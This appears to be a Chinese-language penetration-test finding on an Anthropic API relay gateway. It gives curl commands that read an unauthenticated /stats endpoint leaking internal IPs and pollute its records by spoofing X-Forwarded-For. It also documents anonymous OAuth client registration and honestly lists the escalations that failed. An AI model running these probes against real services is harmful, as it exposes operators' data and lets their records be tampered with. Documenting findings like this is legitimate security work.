# 中转网关本地层的匿名统计面（可读 + 可写污染）

## 前置条件
- 9000/9001 公网可达；**明文 HTTP**（打 https 报 wrong version number）
- 无需凭据；curl 必带 `--noproxy '*'`
- 链路三层：Cloudflare → 本地 Express（`X-Powered-By: Express`）→ 上游 Anthropic 反代

## 判据（按序）
### 1) 匿名读统计（主判据）
```
curl -sS --noproxy '*' http://TARGET:9000/stats
```
→ 200，chunked，字段：`all_ip_stats{日期:{IP:count}}`、`today_ip_stats`、`today_channel_total`、`today_ip_total`、`today_ip_unique`、`date`、`timestamp`
敏感点：`172.23.0.1`（Docker bridge 网关）、`10.0.0.1/2/3`、`127.0.0.1`、`198.18.x/15`（基准测试保留段）

### 2) 方法不受限
```
curl -sS --noproxy '*' -X POST http://TARGET:9000/stats -H 'content-type: application/json' -d '{}'
```
→ 同样 200 返回同一份数据

### 3) 证明 XFF 落盘（关键，可写）
```
# 先读基线，确认 today_ip_stats 中无 203.0.113.77
curl -sS --noproxy '*' -X POST http://TARGET:9000/v1/messages \
  -H 'content-type: application/json' -H 'X-Forwarded-For: 203.0.113.77' \
  -d '{"model":"claude-3-5-haiku-20241022","max_tokens":4,"messages":[{"role":"user","content":"probe-xff-marker"}]}'
curl -sS --noproxy '*' http://TARGET:9000/stats
```
→ today_ip_stats 出现 `"203.0.113.77":1` → 统计键取自客户端头，匿名者可任意灌入/抹除/栽赃

### 4) 匿名 OAuth DCR（发凭据但不给用）
```
curl -sS --noproxy '*' -X POST http://TARGET:9000/register -H 'content-type: application/json' \
  -d '{"client_name":"probe","redirect_uris":["http://localhost/cb"],"grant_types":["authorization_code","refresh_token"],"response_types":["code"],"token_endpoint_auth_method":"client_secret_post"}'
```
→ 201，返回 `client_id` + 64hex `client_secret`，头 `Ratelimit-Policy: 20;w=3600`、`Access-Control-Allow-Origin: *`
→ 但 `POST /token` 用该真实 client（form/json/query/Basic、`client_id` 与 `clientId`）恒 `429/247B {"error":"invalid_request",...,"path":["client_id"],"message":"Invalid input: expected string, received undefined"}` = **死端点，不可升级为身份**

## 成立 / 证否
- 成立：`/stats` 匿名 200 且含内网 IP；伪造 XFF 后统计出现该 IP
- 证否：返回 401/403 或空对象；XFF 未被记录；`/token` 能换出 access_token

## 边界（诚实声明）
- 该面**不能**升级为权限：无 RCE、无 SSRF（body 内 `base_url/api_base/upstream/proxy/channel` 被忽略）、无 Host/absolute-URI/CONNECT 代理、七种信任 IP 头无法绕过管理员门、本地层其余 40+ 路径统一 429/Content-Length:0
- `POST /v1/messages` 仅 `claude-3-5-haiku-20241022` 返 200，且 id 恒 `msg_01D8eyYPn7BzgyAgRthVQDbF`、text 恒 `"1"` → mock 回放，未消耗上游算力（可用“换 prompt 后 id/text 是否变化”自行判定）

## 坑
- 不带 `--noproxy '*'` 会走本机代理，结论被污染
- 9001 与 9000 同服务双实例，只测一个会漏判"是否双端口同构"
- 大量路径返 `429 + Content-Length: 0` 是**本地层统一兜底**而非限流；用随机路径对照即可识别（随机路径同为 429/0B）